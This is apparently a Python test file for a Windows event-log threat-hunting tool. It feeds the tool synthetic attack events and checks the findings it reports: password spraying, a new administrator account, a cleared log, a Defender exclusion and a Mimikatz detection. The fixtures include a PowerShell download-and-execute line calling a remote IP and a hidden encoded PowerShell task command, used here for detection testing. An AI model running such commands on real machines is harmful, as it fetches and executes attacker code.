import sys, re
import os; sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))
import log_hunter as lh

NS = 'xmlns="http://schemas.microsoft.com/win/2004/08/events/event"'
def ev(channel, eid, time, data=None, userdata=None, level="4"):
    ed = ""
    if data is not None:
        ed = "<EventData>" + "".join(f"<Data Name='{k}'>{v}</Data>" for k, v in data.items()) + "</EventData>"
    if userdata is not None:
        ed = f"<UserData><X xmlns='http://manifests'>" + "".join(f"<{k}>{v}</{k}>" for k, v in userdata.items()) + "</X></UserData>"
    return (f"<Event {NS}><System><Provider Name='p'/><EventID>{eid}</EventID><Level>{level}</Level>"
            f"<TimeCreated SystemTime='{time}.123Z'/><Channel>{channel}</Channel><Computer>DAVID-PC</Computer></System>{ed}</Event>")

S = "Security"
attack = []
# Password spray from an internet IP: 12 failures, 6 accounts
for i, u in enumerate(["admin", "administrator", "david", "test", "user", "guest"] * 2):
    attack.append(ev(S, 4625, f"2026-12-12T03:{10+i:02d}:00", {"TargetUserName": u, "IpAddress": "185.220.101.4",
                     "LogonType": "10", "Status": "0xC000006D", "SubStatus": "0xC0000064" if u != "david" else "0xC000006A"}))
# ...then success for david from the same IP via RDP
attack.append(ev(S, 4624, "2026-12-12T03:30:00", {"TargetUserName": "david", "IpAddress": "185.220.101.4", "LogonType": "10"}))
# a few local typos (should be low)
for i in range(3):
    attack.append(ev(S, 4625, f"2026-12-11T08:0{i}:00", {"TargetUserName": "david", "IpAddress": "-", "LogonType": "2", "Status": "0xC000006A"}))
attack.append(ev(S, 4720, "2026-12-12T03:35:00", {"TargetUserName": "support_svc", "SubjectUserName": "david"}))
attack.append(ev(S, 4732, "2026-12-12T03:36:00", {"TargetUserName": "Administrators", "MemberName": "-", "MemberSid": "S-1-5-21-1-1001", "SubjectUserName": "david"}))
attack.append(ev(S, 4698, "2026-12-12T03:40:00", {"TaskName": "\\OneDriveUpdater", "SubjectUserName": "david",
                 "TaskContent": "&lt;Task&gt;&lt;Exec&gt;&lt;Command&gt;powershell.exe&lt;/Command&gt;&lt;Arguments&gt;-nop -w hidden -enc SQBFAFgA&lt;/Arguments&gt;&lt;/Exec&gt;&lt;/Task&gt;"}))
attack.append(ev(S, 1102, "2026-12-12T03:50:00", userdata={"SubjectUserName": "david"}))
system = [
    ev("System", 7045, "2026-12-12T03:41:00", {"ServiceName": "WinSvcHelper", "ImagePath": "C:\\Users\\Public\\svc.exe"}),
    ev("System", 7045, "2026-12-01T10:00:00", {"ServiceName": "Google Updater", "ImagePath": "\"C:\\Program Files\\Google\\GoogleUpdater\\updater.exe\" --system"}),
]
defender = [
    ev("Microsoft-Windows-Windows Defender/Operational", 5007, "2026-12-12T03:38:00", {"New Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\Users\\Public = 0x0"}),
    ev("Microsoft-Windows-Windows Defender/Operational", 1116, "2026-12-12T03:39:00", {"Threat Name": "HackTool:Win32/Mimikatz", "Severity Name": "High", "Path": "file:_C:\\Users\\Public\\m.exe", "Process Name": "C:\\Windows\\explorer.exe"}),
]
ps = [
    ev("Microsoft-Windows-PowerShell/Operational", 4104, "2026-12-12T03:37:00", {"MessageNumber": "1", "MessageTotal": "1", "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://45.1.2.3/a.ps1')", "ScriptBlockId": "b1", "Path": ""}, level="3"),
    ev("Microsoft-Windows-PowerShell/Operational", 4104, "2026-12-12T03:37:01", {"MessageNumber": "1", "ScriptBlockText": "Get-ChildItem C:\\", "ScriptBlockId": "b2"}),
]
rdp = [ev("Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational", 1149, "2026-12-12T03:29:59",
          userdata={"Param1": "david", "Param2": "", "Param3": "185.220.101.4"})]

BY_CHANNEL = {"Security": attack, "System": system, "Microsoft-Windows-Windows Defender/Operational": defender,
              "Microsoft-Windows-PowerShell/Operational": ps,
              "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational": rdp}
calls = []
def fake_run(args):
    calls.append(args)
    target = args[1]
    xp = next(a for a in args if a.startswith("/q:"))
    assert args[0] == "qe" and "/f:xml" in args
    if target == "Microsoft-Windows-TaskScheduler/Operational":
        return "", "Failed to read: The specified channel could not be found."
    ids = {int(x) for x in re.findall(r"EventID=(\d+)", xp)}
    out = [e for e in BY_CHANNEL.get(target, []) if int(re.search(r"<EventID>(\d+)<", e).group(1)) in ids]
    if "LogonType" in xp:
        out = [e for e in out if "'LogonType'>10<" in e or "'LogonType'>3<" in e]
    return "\r\n".join(out), ""
lh.run_wevtutil = fake_run

h = lh.Hunt()
evs = lh.collect(168, None, 3000, h)
assert any("timediff(@SystemTime) <= 604800000" in c[2] for c in calls)
assert all(not any("/lf" in a for a in c) for c in calls)
for fn in (lh.hunt_logons, lh.hunt_accounts, lh.hunt_persistence, lh.hunt_evasion, lh.hunt_powershell):
    fn(evs, h)
report = lh.render(h, 168, None)
print(report)
t = " | ".join(f"{f.severity}:{f.title}" for f in h.findings)
for must in ["high:Password spraying from 185.220.101.4", "high:Successful logon after repeated failures", "medium:Guessing user names",
             "low:Repeated failed logons from -", "medium:New user account created: support_svc", "high:Account added to group 'Administrators'",
             "high:Scheduled task with a suspicious command", "high:Security event log was cleared", "high:New service with a suspicious command: WinSvcHelper",
             "info:New service installed: Google Updater", "high:Defender exclusion added", "high:Defender detected: HackTool",
             "high:Suspicious PowerShell - download and run", "medium:RDP login from internet address"]:
    assert must in t, (must, t)
assert "Get-ChildItem" not in report
assert any("TaskScheduler" in n for n in h.notes)
assert h.score == 100

# File mode uses /lf and Channel filter instead of time
calls.clear(); lh.collect(24, "C:\\samples\\x.evtx", 100, lh.Hunt())
assert calls[0][1] == "C:\\samples\\x.evtx" and calls[0][2] == "/lf:true" and "Channel='Security'" in calls[0][3]

# Quiet machine
lh.run_wevtutil = lambda a: ("", "")
h2 = lh.Hunt(); e2 = lh.collect(24, None, 10, h2)
for fn in (lh.hunt_logons, lh.hunt_accounts, lh.hunt_persistence, lh.hunt_evasion, lh.hunt_powershell): fn(e2, h2)
assert h2.score == 0 and lh.verdict(0) == "NOTHING NOTABLE FOUND"

# Access denied note
lh.run_wevtutil = lambda a: ("", "Failed to read: Access is denied.") if a[1] == "Security" else ("", "")
h3 = lh.Hunt(); lh.collect(24, None, 10, h3); assert any("Administrator" in n for n in h3.notes)
print("\nHUNTER TESTS PASSED")
